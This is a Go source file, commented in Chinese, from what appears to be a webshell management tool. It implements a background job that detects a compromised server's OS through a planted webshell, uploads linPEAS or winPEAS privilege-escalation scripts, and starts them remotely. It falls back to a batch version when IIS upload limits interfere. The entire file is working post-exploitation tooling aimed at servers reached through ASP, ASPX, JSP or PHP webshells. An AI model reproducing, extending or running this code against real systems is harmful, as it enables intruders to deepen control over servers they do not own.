package api

import (
	"aspartame/internal/engine"
	"aspartame/internal/engine/fileops"
	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
	"context"
	"errors"
	"log/slog"
	"os"
	"path/filepath"
	"strings"
	"time"
)

// runPrivescJob 是后台任务：识别 → 下载 → 上传 → 后台启动。
func (s *Server) runPrivescJob(job *privescJob, req privescRequest) {
	ctx, cancel := context.WithTimeout(context.Background(), 45*time.Minute)
	defer cancel()

	card, err := s.engine.Card(ctx, job.Card)
	if err != nil {
		job.fail("读取卡片失败: " + err.Error())
		return
	}

	job.setStage(privescStageDetecting, "正在识别目标系统（Windows / Linux）…")
	info := privesc.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	if info.OS == "" {
		job.fail("无法确定目标系统 OS，请先在卡片上执行“测试连接”")
		return
	}
	job.mu.Lock()
	job.OS, job.Arch, job.Windows = info.OS, info.Arch, info.Windows
	job.Asset = privesc.AssetName(info, req.Lite)
	job.mu.Unlock()

	job.setStage(privescStageDownload, "正在准备提权脚本…")
	asset, err := privesc.EnsureAsset(ctx, s.opts.DataDir, info, req.Lite, req.Refresh)
	if err != nil {
		job.fail("准备 PEASS 失败: " + err.Error())
		return
	}

	dirs := privescDirCandidates(req.Dir, card, info.Windows)
	var lastErr error
	for _, dir := range dirs {
		if dir == "" {
			continue
		}
		job.mu.Lock()
		job.Dir = dir
		job.mu.Unlock()
		if res := s.engine.Files().Mkdir(ctx, card, dir); !res.Success {
			lastErr = errors.New(res.Message)
			continue
		}

		usedAsset, uploaded, upErr := s.uploadPrivescAsset(ctx, card, job, dir, info, asset, req)
		if upErr != nil {
			lastErr = upErr
			continue
		}
		asset = usedAsset
		_ = uploaded

		var runner string
		var runnerName string
		if info.Windows {
			runnerName = "run_" + job.ID + ".bat"
			runner = privesc.WindowsRunner(dir, job.Remote, job.Output, job.Done)
		} else {
			runnerName = "run_" + job.ID + ".sh"
			runner = privesc.LinuxRunner(dir, job.Remote, job.Output, job.Done, req.Full, req.Quick)
		}
		job.mu.Lock()
		job.Runner = privesc.RemoteJoin(dir, runnerName)
		job.mu.Unlock()

		job.setStage(privescStageUploading, "正在上传执行脚本…")
		res := s.uploadPrivescFile(ctx, job, card, job.Runner, []byte(runner))
		if !res.Success {
			lastErr = errors.New("上传执行脚本失败: " + res.Message)
			continue
		}

		job.setStage(privescStageStarting, "正在目标端后台启动脚本…")
		start := privesc.StartCommand(info, dir, job.Runner)
		resp := s.engine.Exec(ctx, card, start, engine.ExecOptions{Timeout: 30 * time.Second})
		if resp == nil || !resp.OK || !strings.Contains(resp.Body, "STARTED") {
			body := ""
			if resp != nil {
				body = strings.TrimSpace(resp.Body)
			}
			if body != "" {
				body = ": " + clipText(body, 300)
			}
			lastErr = errors.New("启动脚本失败" + body)
			continue
		}

		job.mu.Lock()
		job.Stage = privescStageRunning
		job.Message = "脚本已在后台运行…"
		job.RunStart = time.Now()
		outPath, donePath, runnerPath, remotePath, assetName := job.Output, job.Done, job.Runner, job.Remote, job.Asset
		job.mu.Unlock()
		slog.Debug("privesc: 后台任务已启动", "job", job.ID, "card", card.Name,
			"windows", job.Windows, "asset", assetName, "runner", runnerPath, "remote", remotePath,
			"output", outPath, "done", donePath, "start", clipText(start, 800))
		go s.watchPrivescJob(job, privescRunLimit(req))
		return
	}

	if lastErr == nil {
		lastErr = errors.New("没有可用的远端目录")
	}
	job.fail("启动提权脚本失败: " + lastErr.Error())
}

// uploadPrivescAsset 上传 PEASS 资产；Windows exe 失败时自动降级为 winPEAS.bat。
func (s *Server) uploadPrivescAsset(
	ctx context.Context, card *model.Card, job *privescJob, dir string,
	info privesc.TargetInfo, asset *privesc.Asset, req privescRequest,
) (*privesc.Asset, bool, error) {
	ext := strings.ToLower(filepath.Ext(asset.Name))
	remote := privesc.RemoteJoin(dir, "peass_"+job.ID+ext)
	job.mu.Lock()
	job.Asset = asset.Name
	job.Cached = asset.FromCache
	job.Local = asset.Local
	job.Version = asset.LastModified
	job.Warning = asset.Warning
	job.Remote = remote
	job.Output = privesc.RemoteJoin(dir, "peass_"+job.ID+".txt")
	job.Done = privesc.RemoteJoin(dir, "peass_"+job.ID+".done")
	job.Size = asset.Size
	job.Bytes = 0
	job.Stage = privescStageUploading
	job.Message = "正在上传 " + asset.Name + "（" + privesc.FormatSize(asset.Size) + "）…"
	job.mu.Unlock()

	data, err := os.ReadFile(asset.Path)
	if err != nil {
		return asset, false, errors.New("读取本机 PEASS 缓存失败: " + err.Error())
	}
	// Windows 下载/另存的 linpeas.sh 常带 CRLF；目标端 sh/dash 会把 `in\r` 当坏 token
	// （line 102: word unexpected (expecting "in")）。上传前统一成 LF。
	if strings.HasSuffix(strings.ToLower(asset.Name), ".sh") {
		data = privesc.NormalizeShellScript(data)
	}
	res := s.uploadPrivescFile(ctx, job, card, remote, data)
	if res.Success {
		return asset, true, nil
	}

	// ASP/ASPX 目标上传 12MB winPEAS.exe 可能被 IIS 请求上限拦住，自动换 winPEAS.bat。
	// JSP/PHP 走分块上传，失败通常是目标端杀软占用文件（已自动退避重试）；
	// 这种情况不再静默降级到有缺陷的 bat，而是把错误直接报给用户。
	if info.Windows && !req.Lite && strings.HasSuffix(strings.ToLower(asset.Name), ".exe") && isIISShell(card) {
		bat, batErr := privesc.EnsureAsset(ctx, s.opts.DataDir, info, true, req.Refresh)
		if batErr == nil {
			ext = ".bat"
			remote = privesc.RemoteJoin(dir, "peass_"+job.ID+ext)
			job.mu.Lock()
			job.Asset = bat.Name
			job.Cached = bat.FromCache
			job.Local = bat.Local
			job.Version = bat.LastModified
			job.Warning = joinWarnings(bat.Warning, "winPEAS.exe 上传失败（"+res.Message+"），已自动改用 winPEAS.bat")
			job.Remote = remote
			job.Size = bat.Size
			job.Bytes = 0
			job.Message = "正在上传 " + bat.Name + "（" + privesc.FormatSize(bat.Size) + "）…"
			job.mu.Unlock()
			data, readErr := os.ReadFile(bat.Path)
			if readErr == nil {
				res2 := s.uploadPrivescFile(ctx, job, card, remote, data)
				if res2.Success {
					return bat, true, nil
				}
				return bat, false, errors.New("上传 winPEAS.bat 失败: " + res2.Message)
			}
			return bat, false, errors.New("读取 winPEAS.bat 缓存失败: " + readErr.Error())
		}
	}
	return asset, false, errors.New("上传 " + asset.Name + " 失败: " + res.Message)
}

// uploadPrivescFile 上传执行脚本 / PEASS 资产：既刷新任务卡上的 Bytes
// （提权面板就地显示），也在传输注册表登记一条（全局托盘才有速率与剩余时间）。
func (s *Server) uploadPrivescFile(ctx context.Context, job *privescJob, card *model.Card, remote string, data []byte) fileops.OpResult {
	job.mu.Lock()
	tid := job.TransferID
	job.mu.Unlock()
	uctx, t := s.beginTransfer(ctx, fileops.SinkSpec{
		ID:    tid,
		Kind:  fileops.KindUpload,
		Card:  card.Name,
		Path:  remote,
		Name:  filepath.Base(remote),
		Total: int64(len(data)),
	})
	defer t.End(errTransferAbort)
	res := s.engine.Files().Upload(uctx, card, remote, data, true, func(p fileops.Progress) {
		job.mu.Lock()
		job.Bytes = p.Done
		if p.Total > 0 {
			job.Size = p.Total
		}
		job.mu.Unlock()
		t.Progress(p)
	})
	fileops.EndWith(t, res)
	return res
}

// privescRunLimit 返回软超时时长：到点后自动停止远端脚本并保留部分结果。
func privescRunLimit(req privescRequest) time.Duration {
	if req.Full {
		return privescFullRunLimit
	}
	if req.Quick {
		return privescQuickRunLimit
	}
	return privescFastRunLimit
}

// isIISShell 判断 WebShell 是否属于 IIS/ASP 系（经典 ASP 有明显更小的请求体上限）。
func isIISShell(card *model.Card) bool {
	switch strings.ToUpper(strings.TrimSpace(card.Type)) {
	case "ASP", "ASPX", "ASHX", "ASMX":
		return true
	}
	return false
}
